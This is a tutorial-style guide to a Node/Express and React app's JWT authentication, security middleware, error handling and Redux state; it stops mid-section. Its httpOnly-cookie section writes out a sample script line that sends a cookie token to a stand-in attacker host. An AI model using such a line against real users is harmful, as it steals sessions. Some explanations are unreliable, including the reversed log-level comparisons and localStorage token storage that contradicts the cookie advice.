# 📖 Complete Code Explanation & Navigation Guide

## Table of Contents
1. [JWT Authentication System](#-1-jwt-authentication-system)
2. [Security Setup](#-2-security-setup)
3. [Backend Architecture](#-3-structured-backend-architecture)
4. [Global Error Handling & Logging](#-4-global-error-handling--logging)
5. [Redux Toolkit & RTK Query](#-5-redux-toolkit--rtk-query)
6. [React Router & Protected Routes](#-6-react-router--protected-routes)
7. [Tailwind CSS](#-7-tailwind-css)
8. [Axios Interceptors](#-8-axios-interceptors)

---

# 🔐 1. JWT Authentication System

## Overview
JWT (JSON Web Token) is a secure way to authenticate users. When a user logs in, we generate a token that contains user information and send it back. The client stores it and sends it with every request to prove they're authenticated.

---

## A. User Model (Database Schema)

### File Location
```
server/src/models/User.js
```

### Navigate to File
```bash
# On Mac/Linux
open server/src/models/User.js

# Or use VS Code
code server/src/models/User.js
```

### Code Explanation

```javascript
import mongoose from 'mongoose';
import bcrypt from 'bcryptjs';

const userSchema = new mongoose.Schema(
  {
    firstName: {
      type: String,
      required: [true, 'First name is required'],
      trim: true,
    },
    lastName: {
      type: String,
      required: [true, 'Last name is required'],
      trim: true,
    },
    email: {
      type: String,
      required: [true, 'Email is required'],
      unique: true,
      lowercase: true,
      match: [/^\w+([\.-]?\w+)*@\w+([\.-]?\w+)*(\.\w{2,3})+$/, 'Please provide a valid email'],
    },
    password: {
      type: String,
      required: [true, 'Password is required'],
      minlength: 6,
      select: false,  // Don't return password by default
    },
    role: {
      type: String,
      enum: ['user', 'interviewer', 'admin'],
      default: 'user',
    },
    avatar: {
      type: String,
      default: null,
    },
    isActive: {
      type: Boolean,
      default: true,
    },
  },
  {
    timestamps: true,  // Adds createdAt and updatedAt
  }
);

// Pre-save hook: Hash password before saving
userSchema.pre('save', async function (next) {
  if (!this.isModified('password')) {
    return next();
  }

  try {
    const salt = await bcrypt.genSalt(10);  // Generate salt (10 rounds)
    this.password = await bcrypt.hash(this.password, salt);  // Hash password
    next();
  } catch (error) {
    next(error);
  }
});

// Instance method: Compare plain password with hashed password
userSchema.methods.comparePassword = async function (plainPassword) {
  return bcrypt.compare(plainPassword, this.password);
};

// Remove password from JSON response
userSchema.methods.toJSON = function () {
  const user = this.toObject();
  delete user.password;
  return user;
};

const User = mongoose.model('User', userSchema);
export default User;
```

### What This Does

| Part | Explanation |
|------|-------------|
| **firstName, lastName** | User's name fields |
| **email** | Unique email with validation regex |
| **password** | Will be hashed before storing (never raw) |
| **select: false** | Password not returned unless explicitly requested |
| **role** | User type (user/interviewer/admin) for future role-based access |
| **pre('save')** | Hook that runs BEFORE saving - hashes password automatically |
| **comparePassword()** | Method to verify login password matches stored hash |
| **toJSON()** | Removes password when converting user to JSON |

### Flow Example
```
User enters password "hello123"
         ↓
pre('save') hook runs
         ↓
bcrypt.genSalt(10) creates random salt
         ↓
password hashed: "hello123" → "$2a$10$abcd..." (irreversible)
         ↓
Hashed password stored in DB
         ↓
When logging in:
  plainPassword "hello123" compared against "$2a$10$abcd..."
  ↓
  If match → authentication successful
```

---

## B. Auth Controller (Business Logic)

### File Location
```
server/src/controllers/authController.js
```

### Navigate to File
```bash
code server/src/controllers/authController.js
```

### Complete Code Breakdown

```javascript
import jwt from 'jsonwebtoken';
import User from '../models/User.js';
import { HTTP_STATUS, ERROR_MESSAGES, SUCCESS_MESSAGES, JWT_CONFIG, REDIS_KEYS } from '../config/constants.js';
import { ApiResponse, ApiError } from '../utils/responseFormatter.js';
import asyncHandler from '../utils/asyncHandler.js';
import { getRedisClient } from '../config/redis.js';

// ============================================
// HELPER FUNCTION: Generate JWT Token
// ============================================
const generateToken = (userId) => {
  return jwt.sign(
    { userId },                    // Payload (what's inside token)
    JWT_CONFIG.SECRET,             // Secret key (server keeps this private)
    {
      expiresIn: JWT_CONFIG.EXPIRE,  // Token expires in 7 days
    }
  );
};

// ============================================
// REGISTER: Create new user account
// ============================================
const register = asyncHandler(async (req, res) => {
  const { firstName, lastName, email, password, confirmPassword } = req.body;

  // 1. Validate all fields are provided
  if (!firstName || !lastName || !email || !password) {
    throw new ApiError(HTTP_STATUS.BAD_REQUEST, 'All fields are required');
  }

  // 2. Validate passwords match
  if (password !== confirmPassword) {
    throw new ApiError(HTTP_STATUS.BAD_REQUEST, 'Passwords do not match');
  }

  // 3. Check if user already exists
  const existingUser = await User.findOne({ email });
  if (existingUser) {
    throw new ApiError(HTTP_STATUS.CONFLICT, ERROR_MESSAGES.USER_EXISTS);
  }

  // 4. Create new user (password hashed automatically by pre-save hook)
  const user = await User.create({
    firstName,
    lastName,
    email,
    password,
  });

  // 5. Generate JWT token
  const token = generateToken(user._id);

  // 6. Set secure cookie
  res.status(HTTP_STATUS.CREATED).cookie('accessToken', token, {
    httpOnly: true,              // Can't access from JavaScript
    secure: process.env.NODE_ENV === 'production',  // Only HTTPS in production
    sameSite: 'lax',             // CSRF protection
    maxAge: 7 * 24 * 60 * 60 * 1000,  // 7 days in milliseconds
  });

  // 7. Send response with user data and token
  res.json(
    new ApiResponse(HTTP_STATUS.CREATED, {
      user: user.toJSON(),  // Calls toJSON() to remove password
      token,
    }, SUCCESS_MESSAGES.CREATED)
  );
});

// ============================================
// LOGIN: Authenticate user and generate token
// ============================================
const login = asyncHandler(async (req, res) => {
  const { email, password } = req.body;

  // 1. Validate email and password provided
  if (!email || !password) {
    throw new ApiError(HTTP_STATUS.BAD_REQUEST, 'Email and password are required');
  }

  // 2. Find user by email (explicitly select password with .select('+password'))
  const user = await User.findOne({ email }).select('+password');
  if (!user) {
    throw new ApiError(HTTP_STATUS.UNAUTHORIZED, ERROR_MESSAGES.INVALID_CREDENTIALS);
  }

  // 3. Compare provided password with stored hash
  const isPasswordMatch = await user.comparePassword(password);
  if (!isPasswordMatch) {
    throw new ApiError(HTTP_STATUS.UNAUTHORIZED, ERROR_MESSAGES.INVALID_CREDENTIALS);
  }

  // 4. Generate JWT token
  const token = generateToken(user._id);

  // 5. Set secure cookie
  res.status(HTTP_STATUS.OK).cookie('accessToken', token, {
    httpOnly: true,
    secure: process.env.NODE_ENV === 'production',
    sameSite: 'lax',
    maxAge: 7 * 24 * 60 * 60 * 1000,
  });

  // 6. Send response
  res.json(
    new ApiResponse(HTTP_STATUS.OK, {
      user: user.toJSON(),
      token,
    }, SUCCESS_MESSAGES.LOGIN_SUCCESS)
  );
});

// ============================================
// LOGOUT: Blacklist token and clear cookie
// ============================================
const logout = asyncHandler(async (req, res) => {
  // 1. Get token from cookies or headers
  const token = req.cookies?.accessToken || req.headers.authorization?.split(' ')[1];

  // 2. If token exists, blacklist it in Redis
  if (token) {
    const redis = getRedisClient();
    if (redis) {
      const decoded = jwt.decode(token);  // Decode to get expiry time
      const expiryTime = decoded.exp - Math.floor(Date.now() / 1000);  // Time until expiry
      if (expiryTime > 0) {
        // Store in Redis: key = "token:blacklist:{token}", value = "1"
        // Set to expire when JWT expires
        await redis.setEx(`${REDIS_KEYS.TOKEN_BLACKLIST}${token}`, expiryTime, '1');
      }
    }
  }

  // 3. Clear the cookie on client
  res.clearCookie('accessToken');

  // 4. Send success response
  res.json(
    new ApiResponse(HTTP_STATUS.OK, {}, SUCCESS_MESSAGES.LOGOUT_SUCCESS)
  );
});

// ============================================
// GET CURRENT USER: Retrieve logged-in user info
// ============================================
const getCurrentUser = asyncHandler(async (req, res) => {
  // req.user is set by verifyAuth middleware
  const user = await User.findById(req.user.userId);

  if (!user) {
    throw new ApiError(HTTP_STATUS.NOT_FOUND, ERROR_MESSAGES.USER_NOT_FOUND);
  }

  res.json(
    new ApiResponse(HTTP_STATUS.OK, user.toJSON(), SUCCESS_MESSAGES.OK)
  );
});

export { register, login, logout, getCurrentUser };
```

### Key Concepts Explained

**1. asyncHandler Wrapper**
```javascript
const register = asyncHandler(async (req, res) => {
  // All errors thrown here are caught automatically
  // No need for try-catch blocks
});
```

**2. JWT Token Generation**
```javascript
const token = jwt.sign(
  { userId },           // What's encoded in token
  JWT_CONFIG.SECRET,    // Secret key (never share!)
  { expiresIn: '7d' }   // Token valid for 7 days
);
```

**3. Password Hashing Flow**
```
User enters "password123"
         ↓
bcrypt.hash() with 10 salt rounds
         ↓
Stored as: "$2a$10$xyz..." (irreversible)
         ↓
When logging in:
bcrypt.compare("password123", "$2a$10$xyz...")
         ↓
Returns true/false (never shows hash)
```

**4. Token Blacklisting**
```javascript
// On logout, store token in Redis
await redis.setEx(
  `token:blacklist:{token}`,  // Key
  expiryTime,                 // How long until JWT expires
  '1'                         // Value
);

// Later, auth middleware checks if token in blacklist
const isBlacklisted = await redis.get(`token:blacklist:{token}`);
if (isBlacklisted) {
  // Token is logged out, reject request
}
```

---

## C. Auth Middleware (JWT Verification)

### File Location
```
server/src/middleware/auth.js
```

### Code Explanation

```javascript
import jwt from 'jsonwebtoken';
import { HTTP_STATUS, ERROR_MESSAGES, JWT_CONFIG, REDIS_KEYS } from '../config/constants.js';
import { ApiError } from '../utils/responseFormatter.js';
import { getRedisClient } from '../config/redis.js';
import asyncHandler from '../utils/asyncHandler.js';

// ============================================
// verifyAuth: Middleware to check JWT token
// ============================================
const verifyAuth = asyncHandler(async (req, res, next) => {
  try {
    // 1. Get token from cookie or Authorization header
    const token = req.cookies?.accessToken || req.headers.authorization?.split(' ')[1];
    
    if (!token) {
      throw new ApiError(HTTP_STATUS.UNAUTHORIZED, ERROR_MESSAGES.TOKEN_REQUIRED);
    }

    // 2. Check if token is blacklisted (logged out)
    const redis = getRedisClient();
    if (redis) {
      const isBlacklisted = await redis.get(`${REDIS_KEYS.TOKEN_BLACKLIST}${token}`);
      if (isBlacklisted) {
        throw new ApiError(HTTP_STATUS.UNAUTHORIZED, ERROR_MESSAGES.INVALID_TOKEN);
      }
    }

    // 3. Verify token signature and expiry
    const decoded = jwt.verify(token, JWT_CONFIG.SECRET);
    
    // 4. Attach user info to request object
    req.user = decoded;  // Now req.user = { userId, iat, exp }
    
    // 5. Call next middleware/route handler
    next();
  } catch (error) {
    if (error instanceof ApiError) {
      throw error;
    }
    throw new ApiError(HTTP_STATUS.UNAUTHORIZED, ERROR_MESSAGES.INVALID_TOKEN);
  }
});

export { verifyAuth };
```

### How It Works (Flow Diagram)

```
User sends request with token:
GET /api/v1/auth/me
Authorization: Bearer eyJhbGc...

         ↓
verifyAuth middleware runs

         ↓
1. Extract token from header
   token = "eyJhbGc..."

         ↓
2. Check Redis blacklist
   Is token in blacklist? No → Continue
   Is token in blacklist? Yes → Reject (401)

         ↓
3. Verify JWT signature
   jwt.verify(token, SECRET_KEY)
   Valid? Yes → Continue
   Valid? No → Reject (401)

         ↓
4. Attach user to request
   req.user = { userId: "123", iat: ..., exp: ... }

         ↓
5. Call next middleware
   next()

         ↓
Route handler runs
GET /api/v1/auth/me → getCurrentUser()
Uses req.user.userId to fetch user data
```

---

## D. Auth Routes (Endpoints)

### File Location
```
server/src/routes/authRoutes.js
```

### Code Explanation

```javascript
import express from 'express';
import { register, login, logout, getCurrentUser } from '../controllers/authController.js';
import { verifyAuth } from '../middleware/auth.js';

const router = express.Router();

// Public routes
router.post('/register', register);          // POST /api/v1/auth/register
router.post('/login', login);                // POST /api/v1/auth/login

// Protected routes (require verifyAuth middleware)
router.post('/logout', verifyAuth, logout);  // POST /api/v1/auth/logout
router.get('/me', verifyAuth, getCurrentUser);  // GET /api/v1/auth/me

export default router;
```

### Request/Response Examples

**1. Register Request**
```bash
POST /api/v1/auth/register
Content-Type: application/json

{
  "firstName": "John",
  "lastName": "Doe",
  "email": "john@example.com",
  "password": "SecurePass123",
  "confirmPassword": "SecurePass123"
}
```

**Response (201 Created)**
```json
{
  "success": true,
  "statusCode": 201,
  "message": "Resource created successfully",
  "data": {
    "user": {
      "_id": "abc123",
      "firstName": "John",
      "lastName": "Doe",
      "email": "john@example.com",
      "role": "user",
      "isActive": true,
      "createdAt": "2026-05-29T10:00:00Z"
    },
    "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
  }
}
```

**2. Login Request**
```bash
POST /api/v1/auth/login
Content-Type: application/json

{
  "email": "john@example.com",
  "password": "SecurePass123"
}
```

**Response (200 OK)**
```json
{
  "success": true,
  "statusCode": 200,
  "message": "Login successful",
  "data": {
    "user": { /* user object */ },
    "token": "eyJhbGc..."
  }
}
```

**3. Get Current User (Protected)**
```bash
GET /api/v1/auth/me
Authorization: Bearer eyJhbGc...
```

**Response (200 OK)**
```json
{
  "success": true,
  "statusCode": 200,
  "message": "Success",
  "data": {
    "_id": "abc123",
    "firstName": "John",
    "email": "john@example.com",
    /* user data */
  }
}
```

---

# 🔐 2. Security Setup

## Overview
Security is critical. We've implemented multiple layers to protect the application.

---

## A. Helmet.js (Security Headers)

### Where It's Set Up
```
server/src/app.js (Line ~15)
```

### Code
```javascript
import helmet from 'helmet';

app.use(helmet());  // Adds HTTP security headers
```

### What It Does

| Header | Protection |
|--------|-----------|
| `X-Content-Type-Options: nosniff` | Prevents MIME type sniffing |
| `X-Frame-Options: DENY` | Prevents clickjacking attacks |
| `Content-Security-Policy` | Prevents XSS attacks |
| `Strict-Transport-Security` | Forces HTTPS |

### Attack It Prevents
```
Without Helmet:
Attacker creates HTML that looks like your app
User clicks link, browser runs attacker's code
Attacker steals data/cookies

With Helmet:
Browser sees security headers
Blocks suspicious content
User is protected
```

---

## B. CORS (Cross-Origin Resource Sharing)

### Where It's Set Up
```
server/src/app.js (Line ~25)
```

### Code
```javascript
import cors from 'cors';

app.use(
  cors({
    origin: process.env.CORS_ORIGIN || 'http://localhost:5173',
    credentials: true,              // Allow cookies
    methods: ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS'],
    allowedHeaders: ['Content-Type', 'Authorization'],
  })
);
```

### What It Does

```
Frontend at: http://localhost:5173
Backend at:  http://localhost:5000

Without CORS:
Frontend tries to fetch from backend
Browser blocks it (different origin)
Request fails

With CORS:
Frontend sends request
Backend responds with CORS headers
Browser sees: "Origin http://localhost:5173 is allowed"
Request succeeds
```

---

## C. Rate Limiting

### Where It's Set Up
```
server/src/app.js (Line ~48)
```

### Code
```javascript
import rateLimit from 'express-rate-limit';
import { RATE_LIMIT_CONFIG } from './config/constants.js';

const limiter = rateLimit({
  windowMs: RATE_LIMIT_CONFIG.WINDOW_MS,    // 15 minutes
  max: RATE_LIMIT_CONFIG.MAX_REQUESTS,      // 100 requests
  message: 'Too many requests from this IP, please try again later.',
  standardHeaders: true,
  legacyHeaders: false,
});

app.use('/api/', limiter);  // Apply to all /api/* routes
```

### What It Does

```
Attacker tries to brute-force login:
Request 1: ✓ Success
Request 2: ✓ Success
...
Request 100: ✓ Success
Request 101: ✗ Rate limited (429 Too Many Requests)
Request 102: ✗ Still blocked
...
After 15 minutes: Limit resets

Protects against:
- Brute force attacks
- DDoS attacks
- Credential stuffing
```

---

## D. bcryptjs (Password Hashing)

### Where It's Used
```
server/src/models/User.js (Hashing)
server/src/controllers/authController.js (Comparison)
```

### Hashing (User.js)
```javascript
// When password is set/changed, this runs automatically
userSchema.pre('save', async function (next) {
  if (!this.isModified('password')) return next();
  
  try {
    const salt = await bcrypt.genSalt(10);  // Salt rounds
    this.password = await bcrypt.hash(this.password, salt);
    next();
  } catch (error) {
    next(error);
  }
});
```

### Comparison (authController.js)
```javascript
const isPasswordMatch = await user.comparePassword(password);
// Returns true if password matches, false otherwise
```

### Why It's Secure

```
Method 1: Plain text
Password: "password123"
Stored: "password123"
Issue: Anyone with DB access sees passwords

Method 2: Simple hash (MD5)
Password: "password123"
Hash: "482c811da5d5b4bc6d497ffa98491e38"
Issue: Hash tables can reverse it

Method 3: bcrypt (USED)
Password: "password123"
Salt: "$2a$10$abc123..." (random)
Hash: "$2a$10$abc123...xyz" (irreversible)
Issue: Impossible to reverse, unique per password

With bcrypt (10 rounds):
Password: "password123"
Hash 1: "$2a$10$abcd..."
Hash 2: "$2a$10$efgh..."
Same password, different hashes!
Even if hash is stolen, can't use it elsewhere
```

---

## E. HTTP-Only Cookies

### Where It's Set
```
server/src/controllers/authController.js (Lines 40-46, 78-84)
```

### Code
```javascript
res.cookie('accessToken', token, {
  httpOnly: true,              // Can't access from JavaScript
  secure: process.env.NODE_ENV === 'production',  // HTTPS only
  sameSite: 'lax',             // CSRF protection
  maxAge: 7 * 24 * 60 * 60 * 1000,  // 7 days
});
```

### Why httpOnly?

```
Without httpOnly:
document.cookie  // JavaScript can access!
Malicious script:
  let token = document.cookie;
  fetch('attacker.com?token=' + token);  // Steal token!

With httpOnly:
document.cookie  // Empty!
JavaScript can't access
Browser automatically sends cookie with requests
Malicious script can't steal it
```

---

## F. CSRF Protection (sameSite Cookie)

### How It Works

```
sameSite: 'lax' means:
- Same-site requests: Cookie sent ✓
- Cross-site GET: Cookie sent ✓
- Cross-site POST/DELETE: Cookie NOT sent ✗

CSRF Attack Prevention:
Attacker's site: attacker.com
Your site: yourapp.com

Attacker creates form:
<form action="yourapp.com/api/delete" method="POST">
  <input name="id" value="123">
</form>

User clicks button (logged in at yourapp.com)
Form submitted to yourapp.com
But sameSite cookie NOT sent (cross-site)
Request fails (no authentication)
Data safe!
```

---

# 📐 3. Structured Backend Architecture

## Overview
Good architecture = easy to maintain, scale, and debug.

---

## A. Folder Structure Explanation

### Full Path Map
```
server/
├── src/
│   ├── config/              ← Configuration files
│   │   ├── database.js      ← MongoDB connection
│   │   ├── redis.js         ← Redis connection
│   │   └── constants.js     ← All constants centralized
│   │
│   ├── controllers/         ← Business logic
│   │   └── authController.js ← Auth functions
│   │
│   ├── middleware/          ← Request processors
│   │   ├── auth.js          ← JWT verification
│   │   └── errorHandler.js  ← Error catching
│   │
│   ├── models/              ← Database schemas
│   │   └── User.js          ← User schema
│   │
│   ├── routes/              ← API endpoints
│   │   ├── authRoutes.js    ← Auth endpoints
│   │   └── healthRoutes.js  ← Health check
│   │
│   ├── utils/               ← Helper functions
│   │   ├── asyncHandler.js  ← Async error wrapper
│   │   ├── logger.js        ← Logging utility
│   │   └── responseFormatter.js ← Response formatting
│   │
│   ├── app.js               ← Express setup
│   └── server.js            ← Entry point
```

---

## B. Request Flow Through Architecture

```
USER REQUEST
    ↓
1. server.js (Entry Point)
   - Connects MongoDB
   - Connects Redis
   - Starts Express server
    ↓
2. app.js (Express Setup)
   - Applies middleware (Helmet, CORS, etc.)
   - Routes requests to handlers
    ↓
3. Middleware Stack
   ├─ Helmet.js (Security headers)
   ├─ CORS (Origin validation)
   ├─ Morgan (Request logging)
   ├─ Rate limiter (100 req/15min)
   └─ Body parser (JSON parsing)
    ↓
4. Router (authRoutes.js)
   - Matches URL pattern
   - Decides which controller to call
   - May call verifyAuth middleware
    ↓
5. Auth Middleware (Optional)
   - Checks JWT token validity
   - Blacklist check in Redis
   - Sets req.user
    ↓
6. Controller (authController.js)
   - Processes business logic
   - Database operations
   - Error handling
    ↓
7. Model Operations (User.js)
   - Database queries
   - Password hashing
   - Validation
    ↓
8. Response
   - ApiResponse formatter
   - Sends JSON response
   - Status code
    ↓
9. Error Handling
   - asyncHandler catches errors
   - errorHandler middleware processes
   - Returns error response
    ↓
RESPONSE TO CLIENT
```

---

## C. Constants Centralization

### File Location
```
server/src/config/constants.js
```

### Why Centralize?

```
Without centralization:
In authController.js: 200, 201, 400, 401...
In errorHandler.js: 200, 201, 400, 401...
In middleware/auth.js: 200, 201, 400, 401...

If you change status code, update 3+ places
Easy to miss something!
Inconsistent responses!

With centralization:
All constants in one file
Use: HTTP_STATUS.OK = 200
Change once, update everywhere automatically!
```

### Code Example

```javascript
// constants.js
export const HTTP_STATUS = {
  OK: 200,
  CREATED: 201,
  BAD_REQUEST: 400,
  UNAUTHORIZED: 401,
  FORBIDDEN: 403,
  NOT_FOUND: 404,
  CONFLICT: 409,
  INTERNAL_SERVER_ERROR: 500,
};

export const ERROR_MESSAGES = {
  INTERNAL_SERVER_ERROR: 'Internal server error',
  NOT_FOUND: 'Resource not found',
  INVALID_CREDENTIALS: 'Invalid email or password',
  USER_EXISTS: 'User already exists',
  INVALID_TOKEN: 'Invalid or expired token',
};

export const REDIS_KEYS = {
  TOKEN_BLACKLIST: 'token:blacklist:',
  RATE_LIMIT: 'ratelimit:',
  CACHE: 'cache:',
};
```

### Usage Everywhere

```javascript
// In authController.js
throw new ApiError(HTTP_STATUS.BAD_REQUEST, ERROR_MESSAGES.INVALID_CREDENTIALS);

// In middleware/auth.js
throw new ApiError(HTTP_STATUS.UNAUTHORIZED, ERROR_MESSAGES.INVALID_TOKEN);

// In middleware/errorHandler.js
res.status(err.statusCode || HTTP_STATUS.INTERNAL_SERVER_ERROR).json({...});
```

---

# 🛡️ 4. Global Error Handling & Logging

## Overview
Proper error handling prevents crashes and provides useful debugging info.

---

## A. AsyncHandler (Error Wrapper)

### File Location
```
server/src/utils/asyncHandler.js
```

### Navigate
```bash
code server/src/utils/asyncHandler.js
```

### Code
```javascript
// Wrapper for async route handlers to catch errors
const asyncHandler = (fn) => {
  return (req, res, next) => {
    Promise.resolve(fn(req, res, next)).catch(next);
  };
};

export default asyncHandler;
```

### Why Needed?

```
WITHOUT asyncHandler (Manual try-catch):
const register = async (req, res) => {
  try {
    const user = await User.findOne({ email });
    const savedUser = await User.create({...});
    const token = generateToken(...);
    res.json(new ApiResponse(...));
  } catch (error) {
    res.status(500).json({ error: error.message });
  }
};

Issues:
- Repetitive try-catch in every route
- Easy to forget catch block
- Inconsistent error handling

WITH asyncHandler (Automatic):
const register = asyncHandler(async (req, res) => {
  const user = await User.findOne({ email });
  const savedUser = await User.create({...});
  const token = generateToken(...);
  res.json(new ApiResponse(...));
});

Benefits:
- No try-catch needed
- Errors automatically caught
- Passed to error handler
- Cleaner code
```

### How It Works

```
register = asyncHandler(async (req, res) => {
  await User.create({...});  // Error thrown here
});

When called:
1. Express calls register(req, res)
2. Which calls: Promise.resolve(async fn).catch(next)
3. If promise rejects: .catch(next) → passes error to next middleware
4. Error handler catches it
```

---

## B. Error Handler Middleware

### File Location
```
server/src/middleware/errorHandler.js
```

### Navigate
```bash
code server/src/middleware/errorHandler.js
```

### Code Explanation

```javascript
import { HTTP_STATUS, ERROR_MESSAGES } from '../config/constants.js';
import logger from '../utils/logger.js';

// Global error handling middleware
const errorHandler = (err, req, res, next) => {
  // 1. Determine status code
  const statusCode = err.statusCode || HTTP_STATUS.INTERNAL_SERVER_ERROR;
  
  // 2. Determine message
  const message = err.message || ERROR_MESSAGES.INTERNAL_SERVER_ERROR;

  // 3. Log the error (important for debugging)
  logger.error('Error occurred', {
    statusCode,
    message,
    path: req.path,
    method: req.method,
    errors: err.errors || [],
    stack: process.env.NODE_ENV === 'development' ? err.stack : undefined,
  });

  // 4. Send response
  res.status(statusCode).json({
    success: false,
    statusCode,
    message,
    errors: err.errors || [],
    // Only show stack trace in development
    ...(process.env.NODE_ENV === 'development' && { stack: err.stack }),
  });
};

export default errorHandler;
```

### Error Flow

```
Route Handler
    ↓
Error thrown:
  throw new ApiError(HTTP_STATUS.BAD_REQUEST, 'Invalid email')
    ↓
asyncHandler catches it
    ↓
Passes to next(error)
    ↓
Error Handler Middleware
  ├─ Log error (timestamp, path, method, message)
  ├─ Create response
  └─ Send 400 JSON response
    ↓
Client receives error response
```

### Example Error Response

```json
{
  "success": false,
  "statusCode": 400,
  "message": "Invalid email",
  "errors": [],
  "stack": "Error: Invalid email\n at register (authController.js:30)..."
}
```

---

## C. Logger Utility

### File Location
```
server/src/utils/logger.js
```

### Navigate
```bash
code server/src/utils/logger.js
```

### Code Explanation

```javascript
const LOG_LEVELS = {
  error: 0,   // Most important
  warn: 1,
  info: 2,
  debug: 3,   // Least important
};

// Read from env, default to 'info'
const currentLogLevel = LOG_LEVELS[process.env.LOG_LEVEL || 'info'];

const logger = {
  error: (message, data) => {
    if (currentLogLevel >= LOG_LEVELS.error) {
      console.error(JSON.stringify({
        timestamp: new Date().toISOString(),
        level: 'error',
        message,
        data,
      }));
    }
  },
  warn: (message, data) => { /* ... */ },
  info: (message, data) => { /* ... */ },
  debug: (message, data) => { /* ... */ },
};
```

### How Log Levels Work

```
If LOG_LEVEL=debug, you see:
  error: ✓ (0 >= 3)
  warn:  ✓ (1 >= 3)
  info:  ✓ (2 >= 3)
  debug: ✓ (3 >= 3)

If LOG_LEVEL=info, you see:
  error: ✓ (0 >= 2)
  warn:  ✓ (1 >= 2)
  info:  ✓ (2 >= 2)
  debug: ✗ (3 >= 2 is false)

If LOG_LEVEL=error, you see:
  error: ✓ (0 >= 0)
  warn:  ✗ (1 >= 0 is false)
  info:  ✗
  debug: ✗
```

### Usage Examples

```javascript
logger.error('Database connection failed', { host: 'localhost' });
logger.warn('API response time exceeded 5s', { endpoint: '/api/v1/users' });
logger.info('User registered successfully', { userId: '123' });
logger.debug('Request headers', { headers: {...} });
```

---

## D. Response Formatter

### File Location
```
server/src/utils/responseFormatter.js
```

### Code Explanation

```javascript
// Success Response
class ApiResponse {
  constructor(statusCode, data, message = 'Success') {
    this.statusCode = statusCode;
    this.data = data;
    this.message = message;
    this.success = statusCode < 400;  // 200-399 = success
  }
}

// Error Response
class ApiError extends Error {
  constructor(statusCode, message = 'Something went wrong', errors = []) {
    super(message);
    this.statusCode = statusCode;
    this.errors = errors;
    this.data = null;
    Error.captureStackTrace(this, this.constructor);
  }
}

export { ApiResponse, ApiError };
```

### Usage

```javascript
// Success
res.json(new ApiResponse(HTTP_STATUS.OK, user, 'User fetched'));

// Error
throw new ApiError(HTTP_STATUS.NOT_FOUND, 'User not found');
```

### Response Output

```json
{
  "success": true,
  "statusCode": 200,
  "message": "User fetched",
  "data": { "id": "123", "name": "John" }
}
```

---

# ⚛️ 5. Redux Toolkit & RTK Query

## Overview
Redux manages global state on frontend. RTK Query handles API calls.

---

## A. Redux Store Setup

### File Location
```
client/src/app/store.ts
```

### Navigate
```bash
code client/src/app/store.ts
```

### Code Explanation

```typescript
import { configureStore } from '@reduxjs/toolkit';
import authReducer from '../features/auth/authSlice';
import { apiSlice } from '../services/api';

export const store = configureStore({
  reducer: {
    auth: authReducer,              // Auth state slice
    [apiSlice.reducerPath]: apiSlice.reducer,  // API cache
  },
  middleware: (getDefaultMiddleware) =>
    getDefaultMiddleware()
      .concat(apiSlice.middleware),  // RTK Query middleware
});

export type RootState = ReturnType<typeof store.getState>;
export type AppDispatch = typeof store.dispatch;
```

### What This Does

| Part | Purpose |
|------|---------|
| **configureStore** | Creates Redux store with good defaults |
| **reducer** | Define what state looks like |
| **auth: authReducer** | Auth state managed by authSlice |
| **apiSlice** | RTK Query API caching |
| **middleware** | Functions that process actions |

---

## B. Auth Slice (State Management)

### File Location
```
client/src/features/auth/authSlice.ts
```

### Navigate
```bash
code client/src/features/auth/authSlice.ts
```

### Code Breakdown

```typescript
import { createSlice, PayloadAction } from '@reduxjs/toolkit';

// TypeScript interfaces
export interface User {
  _id: string;
  firstName: string;
  lastName: string;
  email: string;
  role: 'user' | 'interviewer' | 'admin';
  avatar?: string;
  isActive: boolean;
  createdAt: string;
  updatedAt: string;
}

export interface AuthState {
  user: User | null;
  token: string | null;
  isLoading: boolean;
  error: string | null;
  isAuthenticated: boolean;
}

// Initial state
const initialState: AuthState = {
  user: null,
  token: localStorage.getItem('accessToken') || null,
  isLoading: false,
  error: null,
  isAuthenticated: !!localStorage.getItem('accessToken'),
};

// Create slice
const authSlice = createSlice({
  name: 'auth',
  initialState,
  reducers: {
    // ========== LOGIN ==========
    loginStart: (state) => {
      state.isLoading = true;
      state.error = null;
    },
    loginSuccess: (state, action: PayloadAction<{ user: User; token: string }>) => {
      state.isLoading = false;
      state.user = action.payload.user;
      state.token = action.payload.token;
      state.isAuthenticated = true;
      state.error = null;
      localStorage.setItem('accessToken', action.payload.token);
    },
    loginFailure: (state, action: PayloadAction<string>) => {
      state.isLoading = false;
      state.error = action.payload;
      state.isAuthenticated = false;
    },

    // ========== LOGOUT ==========
    logoutSuccess: (state) => {
      state.isLoading = false;
      state.user = null;
      state.token = null;
      state.isAuthenticated = false;
      state.error = null;
      localStorage.removeItem('accessToken');
    },

    // ========== REGISTER ==========
    registerStart: (state) => {
      state.isLoading = true;
      state.error = null;
    },
    registerSuccess: (state, action: PayloadAction<{ user: User; token: string }>) => {
      state.isLoading = false;
      state.user = action.payload.user;
      state.token = action.payload.token;
      state.isAuthenticated = true;
      state.error = null;
      localStorage.setItem('accessToken', action.payload.token);
    },

    // ========== UTILITY ==========
    clearError: (state) => {
      state.error = null;
    },
    resetAuth: (state) => {
      state.user = null;
      state.token = null;
      state.isLoading = false;
      state.error = null;
      state.isAuthenticated = false;
      localStorage.removeItem('accessToken');
    },
  },
});

// Export actions and reducer
export const {
  loginStart,
  loginSuccess,
  loginFailure,
  logoutSuccess,
  registerStart,
  registerSuccess,
  clearError,
  resetAuth,
} = authSlice.actions;

export default authSlice.reducer;
```

### Redux State Flow Diagram

```
Component (Login.tsx)
    ↓
User enters email/password, clicks submit
    ↓
useAuth hook
    ↓
dispatch(loginStart())
State: { isLoading: true, error: null }
    ↓
Component shows "Logging in..."
    ↓
API call in background
    ↓
Success:
  dispatch(loginSuccess({ user, token }))
  State: { user, token, isAuthenticated: true, isLoading: false }
  
Failure:
  dispatch(loginFailure(errorMessage))
  State: { error: errorMessage, isLoading: false, isAuthenticated: false }
    ↓
Component shows result
```

---

## C. Custom Redux Hooks

### File Location
```
client/src/app/hooks.ts
```

### Code Explanation

```typescript
import { useDispatch, useSelector } from 'react-redux';
import type { RootState, AppDispatch } from './store';

// Typed dispatch hook
export const useAppDispatch = () => useDispatch<AppDispatch>();

// Typed selector hook
export const useAppSelector = <T,>(selector: (state: RootState) => T) =>
  useSelector<RootState, T>(selector);

// Access store hook
export const useAppStore = () => useStore<RootState>();
```

### Why Custom Hooks?

```
